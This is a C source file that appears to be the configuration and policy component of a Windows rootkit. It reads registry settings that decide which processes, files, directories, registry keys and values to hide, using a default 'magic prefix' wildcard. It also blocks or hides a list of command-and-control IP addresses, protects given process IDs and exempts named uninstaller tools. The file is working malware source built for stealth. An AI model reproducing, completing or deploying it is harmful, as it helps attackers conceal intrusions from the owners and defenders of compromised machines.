#include "pch.h"
#include "requirements.h"
#include <wchar.h>

typedef struct _RK_NAME_LIST {
    WCHAR item[RK_POLICY_MAX][RK_POLICY_CCH];
    ULONG count;
} RK_NAME_LIST;

static RK_NAME_LIST g_images;
static RK_NAME_LIST g_leaves;
static RK_NAME_LIST g_paths;     /* normalized, no trailing backslash */
static RK_NAME_LIST g_regKeys;   /* leaf names (glob ok) or HKLM\... full paths */
static RK_NAME_LIST g_regValues;
static RK_NAME_LIST g_trusted;
static RK_NAME_LIST s_raw;

static DWORD g_ip4[RK_POLICY_MAX];
static ULONG g_ip4Count = 0;
static BYTE g_ip6[RK_POLICY_MAX][16];
static ULONG g_ip6Count = 0;
static DWORD g_protPids[RK_POLICY_MAX];
static ULONG g_protPidCount = 0;

static BOOL g_enabled = TRUE;
static BOOL g_deny = TRUE;
static BOOL g_trustedSelf = FALSE;
static BOOL g_inited = FALSE;
static thread_local BOOL t_bypass = FALSE;
static WCHAR g_selfImage[RK_POLICY_CCH] = { 0 };

static const PCWSTR kDefImages[] = { MAGIC_PREFIX L"*" };
static const PCWSTR kDefRegKeys[] = { MAGIC_PREFIX L"*" };
static const PCWSTR kDefRegValues[] = { MAGIC_PREFIX L"*" };
static const PCWSTR kDefTrusted[] = { L"Uninstall.exe", L"UnloadTool.exe", L"Deployer.exe" };

/* lists */

static void ListClear(RK_NAME_LIST* l) { l->count = 0; }

static void ListAdd(RK_NAME_LIST* l, PCWSTR s) {
    if (!l || !s || !*s || l->count >= RK_POLICY_MAX) return;
    size_t n = wcslen(s);
    if (n >= RK_POLICY_CCH) n = RK_POLICY_CCH - 1;
    memcpy(l->item[l->count], s, n * sizeof(WCHAR));
    l->item[l->count][n] = 0;
    l->count++;
}

static BOOL NameMatch(PCWSTR pat, PCWSTR name) {
    if (!pat || !name || !*pat) return FALSE;
    size_t n = wcslen(pat);
    if (pat[n - 1] == L'*') return _wcsnicmp(pat, name, n - 1) == 0;
    return _wcsicmp(pat, name) == 0;
}

static BOOL ListMatch(const RK_NAME_LIST* l, PCWSTR name) {
    if (!l || !name) return FALSE;
    for (ULONG i = 0; i < l->count; i++) {
        if (NameMatch(l->item[i], name)) return TRUE;
    }
    return FALSE;
}

/* paths */

static PCWSTR StripNtPrefix(PCWSTR p) {
    if (!p) return p;
    if (p[0] == L'\\') {
        if (p[1] == L'?' && p[2] == L'?' && p[3] == L'\\') return p + 4;
        if (p[1] == L'\\' && p[2] == L'?' && p[3] == L'\\') return p + 4;
    }
    return p;
}

static void CopyNormPath(PCWSTR in, WCHAR* out, size_t cc) {
    PCWSTR p = StripNtPrefix(in);
    size_t i = 0;
    while (p[i] && i + 1 < cc) {
        out[i] = (p[i] == L'/') ? L'\\' : p[i];
        i++;
    }
    out[i] = 0;
    while (i > 0 && out[i - 1] == L'\\') out[--i] = 0;
}

static PCWSTR LeafOf(PCWSTR p) {
    if (!p) return L"";
    PCWSTR b = wcsrchr(p, L'\\');
    return b ? b + 1 : p;
}

static BOOL PathUnder(PCWSTR base, PCWSTR path) {
    size_t n = wcslen(base);
    if (!n) return FALSE;
    if (_wcsnicmp(base, path, n) != 0) return FALSE;
    return path[n] == 0 || path[n] == L'\\';
}

/* Normalize a registry path to the HKLM\... / HKU\... form used in config. */
static void RegPathNorm(PCWSTR in, WCHAR* out, size_t cc) {
    PCWSTR rest = in;
    const WCHAR* head = L"";
    if (_wcsnicmp(in, L"\\REGISTRY\\MACHINE\\", 18) == 0) { head = L"HKLM\\"; rest = in + 18; }
    else if (_wcsnicmp(in, L"\\REGISTRY\\USER\\", 15) == 0) { head = L"HKU\\"; rest = in + 15; }
    size_t o = 0;
    for (size_t i = 0; head[i] && o + 1 < cc; i++) out[o++] = head[i];
    for (size_t i = 0; rest[i] && o + 1 < cc; i++) out[o++] = (rest[i] == L'/') ? L'\\' : rest[i];
    out[o] = 0;
    while (o > 0 && out[o - 1] == L'\\') out[--o] = 0;
}

/* config */

static BOOL QueryMultiSz(HKEY key, PCWSTR name, RK_NAME_LIST* list) {
    static WCHAR buf[16384];
    DWORD sz = sizeof(buf);
    DWORD type = 0;
    if (RegQueryValueExW(key, name, nullptr, &type, (LPBYTE)buf, &sz) != ERROR_SUCCESS) return FALSE;
    if (type != REG_MULTI_SZ && type != REG_SZ) return FALSE;
    DWORD cch = sz / sizeof(WCHAR);
    if (cch > 16384) cch = 16384;
    DWORD i = 0;
    while (i < cch && buf[i]) {
        ListAdd(list, &buf[i]);
        while (i < cch && buf[i]) i++;
        i++;
    }
    return TRUE;
}

static void LoadList(HKEY key, PCWSTR name, RK_NAME_LIST* list, const PCWSTR* defs, size_t ndefs) {
    ListClear(list);
    BOOL present = key && QueryMultiSz(key, name, list);
    if (!present || list->count == 0) {
        ListClear(list);
        for (size_t i = 0; i < ndefs; i++) ListAdd(list, defs[i]);
    }
}

static DWORD QueryDword(HKEY key, PCWSTR name, DWORD def) {
    DWORD v = def;
    DWORD sz = sizeof(v);
    DWORD type = 0;
    if (key && RegQueryValueExW(key, name, nullptr, &type, (LPBYTE)&v, &sz) == ERROR_SUCCESS &&
        type == REG_DWORD && sz == 4) return v;
    return def;
}

static BOOL ParseIp4(PCWSTR s, DWORD* out) {
    ULONGLONG v = 0;
    DWORD cur = 0;
    int parts = 0;
    for (PCWSTR p = s;; p++) {
        if (*p >= L'0' && *p <= L'9') {
            cur = cur * 10 + (DWORD)(*p - L'0');
            if (cur > 255) return FALSE;
        } else if (*p == L'.' || *p == 0) {
            if (parts >= 4) return FALSE;
            v |= ((ULONGLONG)cur) << (8 * parts); /* network byte order in memory */
            parts++;
            cur = 0;
            if (*p == 0) break;
        } else {
            return FALSE;
        }
    }
    if (parts != 4) return FALSE;
    *out = (DWORD)v;
    return TRUE;
}

static void LoadIps(HKEY key) {
    g_ip4Count = 0;
    g_ip6Count = 0;
    if (!key) return;
    ListClear(&s_raw);
    if (!QueryMultiSz(key, RK_CONFIG_VALUE_C2IPS, &s_raw)) return;
    for (ULONG i = 0; i < s_raw.count; i++) {
        PCWSTR s = s_raw.item[i];
        if (wcschr(s, L':')) {
            BYTE b[16] = { 0 };
            if (InetPtonW(AF_INET6, s, b) == 1 && g_ip6Count < RK_POLICY_MAX) {
                memcpy(g_ip6[g_ip6Count++], b, 16);
            }
        } else {
            DWORD v = 0;
            if (ParseIp4(s, &v) && g_ip4Count < RK_POLICY_MAX) g_ip4[g_ip4Count++] = v;
        }
    }
}

static void LoadPaths(HKEY key) {
    ListClear(&s_raw);
    BOOL present = key && QueryMultiSz(key, RK_CONFIG_VALUE_HIDEPATHS, &s_raw);
    if (!present || s_raw.count == 0) {
        ListClear(&s_raw);
        ListAdd(&s_raw, HIDE_PATH);
    }
    ListClear(&g_paths);
    WCHAR norm[RK_POLICY_CCH];
    for (ULONG i = 0; i < s_raw.count; i++) {
        CopyNormPath(s_raw.item[i], norm, RK_POLICY_CCH);
        if (norm[0]) ListAdd(&g_paths, norm);
    }
}

static void PolicyLoadAll(void) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, RK_CONFIG_KEY, 0, KEY_READ, &key) != ERROR_SUCCESS) key = nullptr;

    g_enabled = QueryDword(key, RK_CONFIG_VALUE_STATE, 1) != 0;
    g_deny = QueryDword(key, RK_CONFIG_VALUE_DENY, 1) != 0;

    LoadPaths(key);

    /* Directory-entry names hidden everywhere: fixed leaf, magic prefix and
       the leaf of every registered path. */
    ListClear(&g_leaves);
    ListAdd(&g_leaves, HIDE_LEAF);
    ListAdd(&g_leaves, MAGIC_PREFIX L"*");
    for (ULONG i = 0; i < g_paths.count; i++) {
        PCWSTR leaf = LeafOf(g_paths.item[i]);
        if (*leaf) ListAdd(&g_leaves, leaf);
    }

    LoadList(key, RK_CONFIG_VALUE_HIDEIMAGES, &g_images, kDefImages, _countof(kDefImages));
    LoadList(key, RK_CONFIG_VALUE_HIDEREGKEYS, &g_regKeys, kDefRegKeys, _countof(kDefRegKeys));
    LoadList(key, RK_CONFIG_VALUE_HIDEREGVALUES, &g_regValues, kDefRegValues, _countof(kDefRegValues));
    LoadList(key, RK_CONFIG_VALUE_TRUSTED, &g_trusted, kDefTrusted, _countof(kDefTrusted));

    /* Registry key entries may be written in native form; normalize paths. */
    WCHAR norm[RK_POLICY_CCH];
    for (ULONG i = 0; i < g_regKeys.count; i++) {
        if (wcschr(g_regKeys.item[i], L'\\')) {
            RegPathNorm(g_regKeys.item[i], norm, RK_POLICY_CCH);
            if (norm[0]) wcsncpy_s(g_regKeys.item[i], RK_POLICY_CCH, norm, _TRUNCATE);
        }
    }

    LoadIps(key);
    if (key) RegCloseKey(key);

    g_trustedSelf = ListMatch(&g_trusted, g_selfImage);
}

/* api */

void PolicySetBypass(BOOL on) { t_bypass = on ? TRUE : FALSE; }
BOOL PolicyBypassActive(void) { return t_bypass; }

void PolicyInit(void) {
    if (g_inited) return;
    g_inited = TRUE;
    WCHAR exe[MAX_PATH] = { 0 };
    if (GetModuleFileNameW(nullptr, exe, MAX_PATH)) {
        PCWSTR leaf = LeafOf(exe);
        wcsncpy_s(g_selfImage, RK_POLICY_CCH, leaf, _TRUNCATE);
    }
    PolicySetBypass(TRUE);
    PolicyLoadAll();
    PolicySetBypass(FALSE);
}

void PolicyReload(void) {
    PolicySetBypass(TRUE);
    PolicyLoadAll();
    PolicySetBypass(FALSE);
}

BOOL PolicyEnabled(void) { return g_enabled; }
BOOL PolicyDenyAccess(void) { return g_deny; }
BOOL PolicyTrustedSelf(void) { return g_trustedSelf; }

BOOL PolicyHiddenImage(PCWSTR imageName) { return ListMatch(&g_images, imageName); }
BOOL PolicyHiddenLeaf(PCWSTR leaf) { return ListMatch(&g_leaves, leaf); }
BOOL PolicyHiddenKey(PCWSTR name) { return ListMatch(&g_regKeys, name); }
BOOL PolicyHiddenValue(PCWSTR name) { return ListMatch(&g_regValues, name); }

BOOL PolicyProtectedPath(PCWSTR path) {
    if (!path || !*path) return FALSE;
    WCHAR norm[1024];
    CopyNormPath(path, norm, _countof(norm));
    for (ULONG i = 0; i < g_paths.count; i++) {
        if (PathUnder(g_paths.item[i], norm)) return TRUE;
    }
    return FALSE;
}

BOOL PolicyRegPathEntryConfigured(void) {
    for (ULONG i = 0; i < g_regKeys.count; i++) {
        if (wcschr(g_regKeys.item[i], L'\\')) return TRUE;
    }
    return FALSE;
}

BOOL PolicyProtectedRegLeaf(PCWSTR leaf) {
    if (!leaf || !*leaf) return FALSE;
    for (ULONG i = 0; i < g_regKeys.count; i++) {
        if (!wcschr(g_regKeys.item[i], L'\\') && NameMatch(g_regKeys.item[i], leaf)) return TRUE;
    }
    return FALSE;
}

BOOL PolicyProtectedRegPath(PCWSTR fullPath) {
    if (!fullPath || !*fullPath) return FALSE;
    WCHAR norm[1040];
    RegPathNorm(fullPath, norm, _countof(norm));
    PCWSTR leaf = LeafOf(norm);
    for (ULONG i = 0; i < g_regKeys.count; i++) {
        PCWSTR e = g_regKeys.item[i];
        if (wcschr(e, L'\\')) {
            if (PathUnder(e, norm)) return TRUE;
        } else if (NameMatch(e, leaf)) {
            return TRUE;
        }
    }
    return FALSE;
}

BOOL PolicyBlockedIpv4(DWORD addrNetOrder) {
    for (ULONG i = 0; i < g_ip4Count; i++) {
        if (g_ip4[i] == addrNetOrder) return TRUE;
    }
    return FALSE;
}

BOOL PolicyBlockedIpv6(const BYTE* addr16) {
    if (!addr16) return FALSE;
    for (ULONG i = 0; i < g_ip6Count; i++) {
        if (memcmp(g_ip6[i], addr16, 16) == 0) return TRUE;
    }
    return FALSE;
}

void PolicySetProtectedPids(const DWORD* pids, ULONG count) {
    if (count > RK_POLICY_MAX) count = RK_POLICY_MAX;
    if (pids && count) memcpy(g_protPids, pids, count * sizeof(DWORD));
    g_protPidCount = count;
}

BOOL PolicyIsProtectedPid(DWORD pid) {
    if (!pid) return FALSE;
    for (ULONG i = 0; i < g_protPidCount; i++) {
        if (g_protPids[i] == pid) return TRUE;
    }
    return FALSE;
}
